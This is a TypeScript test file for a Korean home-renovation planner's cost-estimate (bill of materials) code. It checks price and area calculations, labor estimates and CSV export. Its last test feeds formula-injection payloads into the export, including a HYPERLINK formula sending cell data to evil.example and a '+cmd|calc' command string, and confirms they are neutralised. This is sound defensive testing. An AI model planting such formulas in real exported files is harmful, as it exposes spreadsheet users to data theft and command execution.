import { describe, expect, it } from 'vitest'
import type { Home, Product, Room, Spot } from '../types.ts'
import { createEmptyHome } from '../store.ts'
import { LABOR_RATES, bomTotals, buildBom, median, productTrade, roomFloorM2, roomWallM2, spotProductCost, spotUsesWholeSurface, toCsv, undecidedAt, undecidedSpots } from './bom.ts'

function product(id: string, category: Product['category'], price: number, extra: Partial<Product> = {}): Product {
  return { id, name: id, category, price, dims: { w: 0, d: 0, h: 0 }, color: '#ccc', tags: [], source: 'user', ...extra }
}

function room(id: string, kind: Room['kind'], w: number, d: number, finishes: Room['finishes'] = {}): Room {
  return {
    id,
    name: id,
    kind,
    points: [
      { x: 0, y: 0 },
      { x: w, y: 0 },
      { x: w, y: d },
      { x: 0, y: d },
    ],
    ceilingHeight: 240,
    finishes,
  }
}

function spot(id: string, roomId: string, category: Spot['category'], extra: Partial<Spot> = {}): Spot {
  return {
    id,
    roomId,
    name: id,
    category,
    position: { x: 0, y: 0 },
    rotation: 0,
    elevation: 0,
    mount: 'floor',
    candidates: [],
    quantity: 1,
    anchors: [],
    status: 'idea',
    ...extra,
  }
}

function fixture(): Home {
  const h = createEmptyHome('테스트')
  h.products = [
    product('floor1', 'flooring', 50_000, { priceUnit: 'm2' }),
    product('paper1', 'wallpaper', 20_000, { priceUnit: 'm2' }),
    product('sofa1', 'sofa', 1_000_000),
    product('sofa2', 'sofa', 2_000_000),
    product('sofa3', 'sofa', 4_000_000),
    product('sw1', 'switch', 30_000, {
      iot: { transports: ['zigbee'], matter: false, role: 'router', power: 'hardwired', needsNeutral: true, capabilities: ['onoff'], localControl: true },
    }),
    product('toilet1', 'toilet', 500_000),
  ]
  // 거실 5m × 4m = 20㎡, 둘레 18m
  h.rooms = [room('living', 'living', 500, 400, { floor: 'floor1', walls: 'paper1' }), room('bath', 'bathroom', 200, 200)]
  h.openings = [{ id: 'o1', kind: 'window', roomId: 'living', edgeIndex: 0, offset: 250, width: 200, height: 150, sill: 90 }]
  h.spots = [
    spot('s_sofa', 'living', 'sofa', { candidates: ['sofa1', 'sofa2', 'sofa3'], chosenProductId: 'sofa2', status: 'decided' }),
    spot('s_sw', 'living', 'switch', { chosenProductId: 'sw1', quantity: 3, status: 'decided' }),
    spot('s_toilet', 'bath', 'toilet', { chosenProductId: 'toilet1' }),
    spot('s_rug', 'living', 'rug', { candidates: ['sofa1', 'sofa3'] }),
  ]
  return h
}

describe('buildBom', () => {
  it('자리 제품은 가격 × 수량', () => {
    const lines = buildBom(fixture())
    const sw = lines.find((l) => l.key === 'p:s_sw')!
    expect(sw.qty).toBe(3)
    expect(sw.total).toBe(90_000)
    expect(sw.trade).toBe('electrical')
    expect(lines.find((l) => l.key === 'p:s_sofa')!.total).toBe(2_000_000)
  })

  it('바닥 마감은 면적 × 1.05', () => {
    const floor = buildBom(fixture()).find((l) => l.key === 'f:living:floor')!
    expect(floor.unit).toBe('㎡')
    expect(floor.qty).toBe(21)
    expect(floor.total).toBe(21 * 50_000)
  })

  it('벽 마감은 둘레 × 천장고 − 창 면적, × 1.1', () => {
    const h = fixture()
    // 18m × 2.4m = 43.2㎡ − 창 2×1.5 = 3㎡ → 40.2㎡
    expect(roomWallM2(h, h.rooms[0])).toBeCloseTo(40.2)
    const walls = buildBom(h).find((l) => l.key === 'f:living:walls')!
    expect(walls.qty).toBeCloseTo(44.2, 1)
  })

  it('인건비: 철거·전기·욕실 설비·청소가 추정으로 붙는다', () => {
    const lines = buildBom(fixture())
    const labor = lines.filter((l) => l.kind === 'labor')
    expect(labor.every((l) => l.estimate)).toBe(true)
    // 바닥 20 + 4 = 24㎡
    expect(labor.find((l) => l.trade === 'demolition')!.total).toBe(24 * LABOR_RATES.demolitionPerM2)
    expect(labor.find((l) => l.trade === 'electrical')!.qty).toBe(3)
    expect(labor.find((l) => l.trade === 'plumbing')!.total).toBe(LABOR_RATES.plumbingPerBathroom)
    expect(labor.find((l) => l.trade === 'cleaning')!.qty).toBe(24)
  })

  it('빈 집이면 빈 BOM', () => {
    expect(buildBom(createEmptyHome())).toEqual([])
  })

  it('면적 단가 자리 제품은 설치 면(mount)을 따르고, 수량을 적으면 그 면적만 계산한다', () => {
    const h = fixture()
    h.products.push(product('tile1', 'tile', 100_000, { priceUnit: 'm2' }))
    h.spots.push(
      // 수량 1(기본) + 벽 → 벽 전체
      spot('s_wall', 'living', 'tile', { chosenProductId: 'tile1', mount: 'wall' }),
      // 수량 1 + 바닥 → 바닥 면적 (예전에는 타일이면 무조건 벽 면적)
      spot('s_floor', 'living', 'tile', { chosenProductId: 'tile1', mount: 'floor' }),
      // 싱크 뒤 벽 타일 1.5㎡
      spot('s_back', 'living', 'tile', { chosenProductId: 'tile1', mount: 'wall', quantity: 1.5 }),
      // 상판은 방 면이 아니므로 수량 그대로
      spot('s_counter', 'living', 'tile', { chosenProductId: 'tile1', mount: 'counter' }),
    )
    const lines = buildBom(h)
    const q = (id: string) => lines.find((l) => l.key === `p:${id}`)!.qty
    expect(q('s_wall')).toBeCloseTo(roomWallM2(h, h.rooms[0]) * 1.1, 1)
    expect(q('s_floor')).toBeCloseTo(roomFloorM2(h.rooms[0]) * 1.05, 1)
    expect(q('s_back')).toBe(1.5)
    expect(lines.find((l) => l.key === 'p:s_back')!.total).toBe(150_000)
    expect(q('s_counter')).toBe(1)
    // 미정 자리 견적도 같은 규칙
    h.spots.push(spot('s_und', 'living', 'tile', { candidates: ['tile1'], mount: 'wall', quantity: 2 }))
    expect(undecidedSpots(h).find((u) => u.spot.id === 's_und')!.median).toBe(200_000)
  })

  it('화면용 자리 금액(spotProductCost)은 견적 줄 금액과 같다', () => {
    const h = fixture()
    const tile = product('tile1', 'tile', 100_000, { priceUnit: 'm2' })
    h.products.push(tile)
    h.spots.push(
      spot('s_wall', 'living', 'tile', { chosenProductId: 'tile1', mount: 'wall' }),
      spot('s_back', 'living', 'tile', { chosenProductId: 'tile1', mount: 'wall', quantity: 1.5 }),
    )
    const lines = buildBom(h)
    for (const id of ['s_wall', 's_back']) {
      const sp = h.spots.find((x) => x.id === id)!
      expect(spotProductCost(h, tile, sp).cost).toBe(lines.find((l) => l.key === `p:${id}`)!.total)
    }
    expect(spotUsesWholeSurface(tile, h.spots.find((x) => x.id === 's_wall')!)).toBe(true)
    expect(spotUsesWholeSurface(tile, h.spots.find((x) => x.id === 's_back')!)).toBe(false)
  })

  it('목공 전 배관이 필요한 시스템 에어컨은 설비 공정, 스탠드 에어컨은 IoT', () => {
    expect(productTrade(product('sys', 'climate', 1, { tags: ['시스템에어컨', '천장매립', '목공전'] }))).toBe('plumbing')
    expect(productTrade(product('stand', 'climate', 1, { tags: ['에어컨', '2in1'] }))).toBe('iot')
    expect(productTrade(product('light', 'lighting', 1))).toBe('electrical')
  })

  it('마감재가 없으면 철거 줄이 없다', () => {
    const h = fixture()
    h.rooms[0].finishes = {}
    expect(buildBom(h).some((l) => l.trade === 'demolition')).toBe(false)
  })
})

describe('bomTotals', () => {
  it('합계와 미정 자리 중앙값', () => {
    const h = fixture()
    const lines = buildBom(h)
    const t = bomTotals(lines, h)
    expect(t.total).toBe(lines.reduce((s, l) => s + l.total, 0))
    expect(t.byKind.product + t.byKind.finish + t.byKind.labor).toBe(t.total)
    expect(Object.values(t.byRoom).reduce((a, b) => a + b, 0)).toBe(t.total)
    expect(t.chosenCount).toBe(3)
    expect(t.undecidedCount).toBe(1)
    // 후보 100만·400만 → 중앙값 250만
    expect(t.undecidedEstimate).toBe(2_500_000)
  })

  it('median', () => {
    expect(median([])).toBe(0)
    expect(median([1, 2, 9])).toBe(2)
    expect(median([1, 3])).toBe(2)
  })

  it('예산 시뮬레이션 보간', () => {
    const u = undecidedSpots(fixture())
    expect(undecidedAt(u, 0)).toBe(1_000_000)
    expect(undecidedAt(u, 0.5)).toBe(2_500_000)
    expect(undecidedAt(u, 1)).toBe(4_000_000)
  })
})

describe('toCsv', () => {
  it('UTF-8 BOM과 따옴표 이스케이프', () => {
    const h = fixture()
    h.spots[0].name = '소파, "큰 것"'
    const csv = toCsv(buildBom(h), h)
    expect(csv.charCodeAt(0)).toBe(0xfeff)
    expect(csv).toContain('"소파, ""큰 것"" · sofa2"')
    expect(csv.split('\r\n')[0]).toContain('금액(원)')
    expect(csv).toContain('합계')
  })

  it('수식으로 시작하는 글자 칸은 무력화하고 숫자 칸은 그대로 둔다', () => {
    const h = fixture()
    h.spots[0].name = '=HYPERLINK("http://evil.example/?d="&A1,"click")'
    h.rooms[0].name = '+cmd|calc'
    h.rooms[1].name = '@SUM(1)'
    const csv = toCsv(buildBom(h), h)
    const cells = csv.split('\r\n').flatMap((r) => r.split(','))
    expect(cells.some((c) => /^"?[=+@]/.test(c))).toBe(false)
    expect(csv).toContain(`"'=HYPERLINK(""http://evil.example/?d=""&A1`)
    expect(csv).toContain("'+cmd|calc")
    expect(csv).toContain("'@SUM(1)")
    // 음수 숫자는 진짜 숫자라 그대로
    const lines = buildBom(h)
    lines[0] = { ...lines[0], total: -5 }
    expect(toCsv(lines, h)).toContain(',-5,')
  })
})
